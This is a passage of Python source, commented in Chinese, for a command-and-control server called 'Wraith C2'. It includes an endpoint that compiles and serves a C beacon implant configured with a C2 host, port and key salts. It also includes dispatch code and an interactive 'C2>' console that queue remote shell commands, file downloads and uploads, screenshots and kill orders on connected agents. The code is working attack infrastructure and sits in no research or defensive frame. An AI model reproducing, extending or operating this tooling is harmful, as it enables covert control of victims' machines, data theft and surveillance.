            return self._json({"error": "gcc_missing", "detail": "服务器上未安装 gcc"}, 503)
        src_rel = cfg.get("build.src", "3c_4.0.c")
        src = os.path.join(BASE, os.path.basename(src_rel))
        if not os.path.exists(src):
            return self._json({"error": "src_missing", "detail": src}, 503)

        # 允许请求覆盖部分 beacon 参数
        if isinstance(body.get("params"), dict):
            merged = copy.deepcopy(cfg.data)
            deep_merge(merged, {"beacon": body["params"]})
            tmp_cfg = _CfgView(merged)
        else:
            tmp_cfg = cfg

        resolved, errs = resolve_beacon(tmp_cfg)
        if errs:
            return self._json({"error": "validation_failed", "fields": errs}, 422)

        if not body.get("force"):
            inc = beacon_inconsistency(cfg, resolved)
            if inc:
                return self._json({"error": "inconsistent", "fields": inc}, 422)

        out_name = str(body.get("out_name") or "beacon")
        if not OUTNAME_RE.fullmatch(out_name):
            return self._json({"error": "validation_failed",
                               "fields": [{"field": "out_name", "msg": "1-64 位 [A-Za-z0-9._-]"}]}, 422)

        job = self.ctx.builds.create(resolved, out_name, src)
        audit("build.create", {"id": job["id"], "target": resolved.get("front_host"),
                               "port": resolved.get("c2_port"), "kdf_fp": job["kdf_fp"]},
              self.client_address[0])
        return self._json({"ok": True, "job": self._job_view(job)}, 202)

    def _api_build_item(self, rest):
        parts = rest.split("/")
        jid = parts[0]
        job = self.ctx.builds.get(jid)
        if not job:
            return self._json({"error": "not found"}, 404)
        if len(parts) == 1:
            if self.command == "DELETE":
                return self._json({"ok": self.ctx.builds.delete(jid)})
            return self._json({"job": self._job_view(job)})
        sub = parts[1]
        if sub == "log":
            q = parse_qs(urlparse(self.path).query)
            off = int(q.get("offset", ["0"])[0] or 0)
            with self.ctx.builds.lock:
                text = "".join(job["log"])
            return self._send_bytes(text[off:].encode("utf-8"), "text/plain; charset=utf-8")
        if sub == "cancel":
            ok = self.ctx.builds.cancel(jid)
            return self._json({"ok": ok})
        if sub == "artifact":
            if job["status"] != "ok" or not os.path.exists(job["out"]):
                return self._json({"error": "not ready", "status": job["status"]}, 409)
            with open(job["out"], "rb") as f:
                data = f.read()
            return self._send_bytes(data, "application/octet-stream", extra={
                "Content-Disposition": 'attachment; filename="%s"' % os.path.basename(job["out"])})
        return self._json({"error": "not found"}, 404)

    # ---------- 静态 ----------

    def _serve_static(self, urlpath):
        rel = urlpath.lstrip("/")
        if rel.startswith("webui/"):
            rel = rel[len("webui/"):]
        if not rel or rel.endswith("/"):
            rel = "index.html"
        if rel.startswith("/") or ".." in rel.split("/"):
            return self._send_bytes(b"", "text/plain", 403)
        fpath = os.path.realpath(os.path.join(WEBUI_DIR, rel))
        if not fpath.startswith(os.path.realpath(WEBUI_DIR) + os.sep):
            return self._send_bytes(b"", "text/plain", 403)
        try:
            with open(fpath, "rb") as f:
                data = f.read()
        except OSError:
            return self._send_bytes(b"Not found", "text/plain", 404)
        ext = os.path.splitext(fpath)[1].lower()
        return self._send_bytes(data, self._MIME.get(ext, "application/octet-stream"))


class _CfgView:
    """给 build 用的只读配置视图（支持 deep_merge 覆盖后解析）"""

    def __init__(self, data):
        self.data = data

    def get(self, path, default=None):
        v = dig(self.data, path)
        return default if v is None else v


# =============================================================================
# 命令分发
# =============================================================================

def dispatch_task(ctx, agent_id, body):
    if not isinstance(body, dict):
        return False, "body must be JSON object"
    a = ctx.agents.get(agent_id)
    if not a:
        return False, "Agent not found"
    t = str(body.get("type", "")).strip().lower()
    if t in ("exec", "cmd", "command"):
        cmd = str(body.get("command", body.get("cmd", "")))
        if not cmd:
            return False, "command required"
        ctx.agents.add_task(agent_id, MSG_EXEC, {"cmd": cmd})
        return True, "Queued EXEC: " + cmd[:60]
    if t == "sleep":
        try:
            sec = int(body.get("seconds", body.get("sec", 60)))
        except (ValueError, TypeError):
            return False, "invalid seconds"
        if not (30 <= sec <= 86400):
            return False, "sleep must be 30-86400s"
        ctx.agents.add_task(agent_id, MSG_SLEEP, {"sec": str(sec)})
        a.lp_interval = sec
        return True, "Sleep set to %ds" % sec
    if t == "download":
        rpath = str(body.get("path", ""))
        if not rpath:
            return False, "path required"
        ctx.agents.add_task(agent_id, MSG_FILE_DL, {"path": rpath},
                            result_kind="download", result_path=rpath)
        return True, "Queued DOWNLOAD: " + rpath
    if t == "upload":
        rpath = str(body.get("path", ""))
        data = str(body.get("data", ""))
        if not rpath or not data:
            return False, "path and base64 data required"
        try:
            base64.b64decode(data, validate=True)
        except Exception:
            return False, "data must be valid base64"
        ctx.agents.add_task(agent_id, MSG_FILE_UL, {"path": rpath, "data": data})
        return True, "Queued UPLOAD: " + rpath
    if t in ("screenshot", "screen"):
        ctx.agents.add_task(agent_id, MSG_SCREEN, {},
                            result_kind="screenshot", result_path="screenshot.png")
        return True, "Queued SCREENSHOT"
    if t in ("exit", "kill"):
        ctx.agents.add_task(agent_id, MSG_EXIT, {})
        return True, "Queued EXIT"
    return False, "unknown task type: " + t


def dispatch_command(ctx, agent_id, command):
    parts = command.split(None, 1)
    cmd = parts[0].lower() if parts else ""
    arg = parts[1] if len(parts) > 1 else ""
    if cmd in ("list", "ls"):
        lines = []
        for aid, ag in ctx.agents.list():
            lines.append("  %s... %s (%s/%s) %s" % (aid[:12], ag.hostname, ag.os_name,
                                                   ag.arch, "ONLINE" if ag.online else "OFFLINE"))
        return True, "\n".join(lines) if lines else "No agents"
    a = ctx.agents.get(agent_id)
    if not a:
        return False, "Agent %s... not found" % agent_id[:12]
    if cmd == "help":
        return True, "cmd <shell> | sleep <sec> | download <path> | upload <path> <data> | screenshot | results | exit"
    if cmd in ("cmd", "exec"):
        if not arg:
            return False, "Usage: cmd <shell command>"
        ctx.agents.add_task(agent_id, MSG_EXEC, {"cmd": arg})
        return True, "Queued EXEC: " + arg[:60]
    if cmd == "sleep":
        try:
            sec = int(arg) if arg.isdigit() else 60
        except ValueError:
            sec = 60
        ctx.agents.add_task(agent_id, MSG_SLEEP, {"sec": str(sec)})
        a.lp_interval = sec
        return True, "Sleep set to %ds" % sec
    if cmd == "download":
        if not arg:
            return False, "Usage: download <remote_path>"
        ctx.agents.add_task(agent_id, MSG_FILE_DL, {"path": arg}, result_kind="download", result_path=arg)
        return True, "Queued DOWNLOAD: " + arg
    if cmd == "upload":
        p = arg.split(None, 1)
        if len(p) < 2:
            return False, "Usage: upload <remote_path> <data>"
        ctx.agents.add_task(agent_id, MSG_FILE_UL, {"path": p[0], "data": p[1]})
        return True, "Queued UPLOAD: " + p[0]
    if cmd in ("screenshot", "screen"):
        ctx.agents.add_task(agent_id, MSG_SCREEN, {}, result_kind="screenshot", result_path="screenshot.png")
        return True, "Queued SCREENSHOT"
    if cmd in ("exit", "kill"):
        ctx.agents.add_task(agent_id, MSG_EXIT, {})
        return True, "Queued EXIT"
    if cmd == "results":
        results = a.results[-10:]
        if not results:
            return True, "No results yet"
        return True, "\n".join("[%s] (%dB) %s" % (r["time"], r["size"], r["data"][:200]) for r in results)
    ctx.agents.add_task(agent_id, MSG_EXEC, {"cmd": command})
    return True, "Queued EXEC: " + command[:60]


# =============================================================================
# 工具函数
# =============================================================================

def _mask(s):
    s = s or ""
    if len(s) <= 4:
        return "*" * len(s)
    return s[:3] + "*" * max(1, len(s) - 5) + s[-2:]


def _flatten_keys(d, prefix=""):
    for k, v in (d or {}).items():
        key = prefix + k
        if isinstance(v, dict):
            for x in _flatten_keys(v, key + "."):
                yield x
        else:
            yield key


def _apply_cli(cfg, args):
    changed = []

    def put(path, value):
        if value is None:
            return
        setdig(cfg.data, path, value)
        changed.append(path)

    put("server.bind_ip", args.host)
    put("server.port", args.port)
    put("server.token", args.token)
    put("server.sni", args.sni)
    put("server.salt", args.salt)
    put("server.tls", True if args.tls else None)
    put("server.cert", args.cert)
    put("server.key", args.key)
    put("server.expected_hostname", args.hostname)
    put("server.admin_token", args.admin_token)
    if args.no_legacy_guess:
        put("server.legacy_guess", False)
    return changed


def banner(cfg, ctx, ctl, scheme):
    host = cfg.get("server.bind_ip")
    port = ctl.port if ctl else cfg.get("server.port")
    gui = "127.0.0.1" if host in ("0.0.0.0", "::") else host
    token = ctx.token
    salt = ctx.salt
    print("")
    print("  3c_server v%s — Wraith C2" % VERSION)
    print("  ------------------------------------------------")
    print("  Listen   : %s:%s (%s)" % (host, port, "tls" if cfg.get("server.tls") else "http"))
    print("  Web GUI  : %s://%s:%s/" % (scheme, gui, port))
    print("  C2 path  : /api/v1/stream , /api/v1/events")
    print("  Token    : %s" % _mask(token))
    print("  SNI      : %s" % ctx.sni)
    print("  Salt     : %s  kdf_fp=%s" % (_mask(salt) if salt else "(未设置，回退 hostname 猜测)", ctx.fp() or "-"))
    print("  Admin    : %s" % ("令牌已设置" if cfg.get("server.admin_token")
                              else "仅本机可用（未设 admin_token）"))
    print("  Config   : %s" % (cfg.path if cfg.loaded else "(未创建，保存后生成)"))
    print("  ------------------------------------------------")
    print("")
    try:
        sys.stdout.flush()
    except Exception:
        pass


# =============================================================================
# 主入口
# =============================================================================

def main(argv=None):
    ap = argparse.ArgumentParser(description="3c_server — 参数化 C2 服务端")
    ap.add_argument("--config", default=CONFIG_PATH, help="配置文件路径")
    ap.add_argument("--host", default=None, help="监听 IP（不填则用配置文件）")
    ap.add_argument("--port", type=int, default=None, help="监听端口")
    ap.add_argument("--token", default=None, help="C2 认证 token（= beacon KEY_SEED）")
    ap.add_argument("--sni", default=None, help="KDF 盐第二段（= beacon SNI_HOST）")
    ap.add_argument("--salt", default=None, help="KDF 盐（= beacon SALT_HOST）")
    ap.add_argument("--hostname", default=None, help="兼容旧 hostname 盐的目标主机名")
    ap.add_argument("--tls", action="store_true", help="启用 TLS")
    ap.add_argument("--cert", default=None, help="证书路径")
    ap.add_argument("--key", default=None, help="私钥路径")
    ap.add_argument("--admin-token", default=None, help="远程管理接口令牌")
    ap.add_argument("--no-legacy-guess", action="store_true", help="关闭 hostname 猜测（老 beacon 将 403）")
    ap.add_argument("--ask-bind", action="store_true", help="无配置时交互输入监听 IP/端口")
    ap.add_argument("--no-web", action="store_true", help="不启动交互式 CLI（Web 仍可用）")
    args = ap.parse_args(argv)

    cfg = Config(args.config)
    cfg.load()

    if args.ask_bind and not cfg.loaded and not args.host:
        try:
            ip = input("监听 IP [0.0.0.0]: ").strip() or "0.0.0.0"
            port = input("监听端口 [8080]: ").strip() or "8080"
            setdig(cfg.data, "server.bind_ip", ip)
            setdig(cfg.data, "server.port", int(port))
        except (EOFError, KeyboardInterrupt, ValueError):
            print("已取消", file=sys.stderr)
            return 2

    _apply_cli(cfg, args)

    errs = validate_all(cfg.data)
    if errs:
        print("[!] 参数校验失败:", file=sys.stderr)
        for e in errs:
            print("    %-28s %s" % (e["field"], e["msg"]), file=sys.stderr)
        return 2

    ctx = Ctx(cfg)
    ctx.builds.ctx = ctx
    ctl = Controller(cfg, ctx)
    ctx.ctl = ctl

    try:
        ctl.start()
    except OSError as e:
        print("[!] 监听失败 %s:%s — %s" % (cfg.get("server.bind_ip"), cfg.get("server.port"), e),
              file=sys.stderr)
        if e.errno in (99, 10049, 10013):
            print("    提示：该地址可能不属于本机网卡；云主机弹性 IP 需先绑定到网卡，"
                  "或设置 net.ipv4.ip_nonlocal_bind=1", file=sys.stderr)
        return 1
    except (ValueError, FileNotFoundError) as e:
        print("[!] 启动失败:", e, file=sys.stderr)
        return 1

    # 配置来源是 CLI 覆盖时不自动落盘；只有 UI 保存才写
    threading.Thread(target=ctl.worker, daemon=True).start()
    threading.Thread(target=cleanup_loop, args=(ctx,), daemon=True).start()

    scheme = "https" if cfg.get("server.tls") else "http"
    banner(cfg, ctx, ctl, scheme)

    if not args.no_web and sys.stdin and sys.stdin.isatty():
        threading.Thread(target=cli_loop, args=(ctx,), daemon=True).start()

    try:
        while True:
            time.sleep(0.5)
    except KeyboardInterrupt:
        print("\n[*] 正在停止 ...")
    finally:
        ctl.shutdown()
    return 0


def cleanup_loop(ctx):
    while True:
        time.sleep(30)
        try:
            ctx.agents.offline_check(timeout=180)
            # 清理过期构建
            keep = int(ctx.cfg.get("build.keep", 20))
            jobs = ctx.builds.list()
            for job in jobs[keep:]:
                ctx.builds.delete(job["id"])
        except Exception:
            pass


def cli_loop(ctx):
    global _cli_active
    _cli_active = True
    selected = {"id": None}
    while True:
        try:
            line = input("C2> ").strip()
            if not line:
                continue
            if line == "help":
                print("  list / use <id前缀> / cmd <命令> / sleep <秒> / download <路径>")
                print("  upload <路径> <数据> / screenshot / results / exit")
                continue
            if line.startswith("use "):
                prefix = line[4:].strip()
                found = None
                for aid, _a in ctx.agents.list():
                    if aid.startswith(prefix):
                        found = aid
                        break
                if found:
                    selected["id"] = found
                    a = ctx.agents.get(found)
                    print("  Selected: %s (%s/%s)" % (a.hostname, a.os_name, a.arch))
                else:
                    print("  Agent '%s' not found" % prefix)
                continue
            if line == "list":
                ok, msg = dispatch_command(ctx, "", "list")
                print(msg)
                continue
            if not selected["id"]:
                print("  Use 'use <agent_id>' first")
                continue
            ok, msg = dispatch_command(ctx, selected["id"], line)
            print("  [%s] %s" % ("OK" if ok else "ERR", msg))
        except (EOFError, KeyboardInterrupt):
            print("\n[*] CLI 退出（服务继续运行）")
            break


if __name__ == "__main__":
    sys.exit(main())
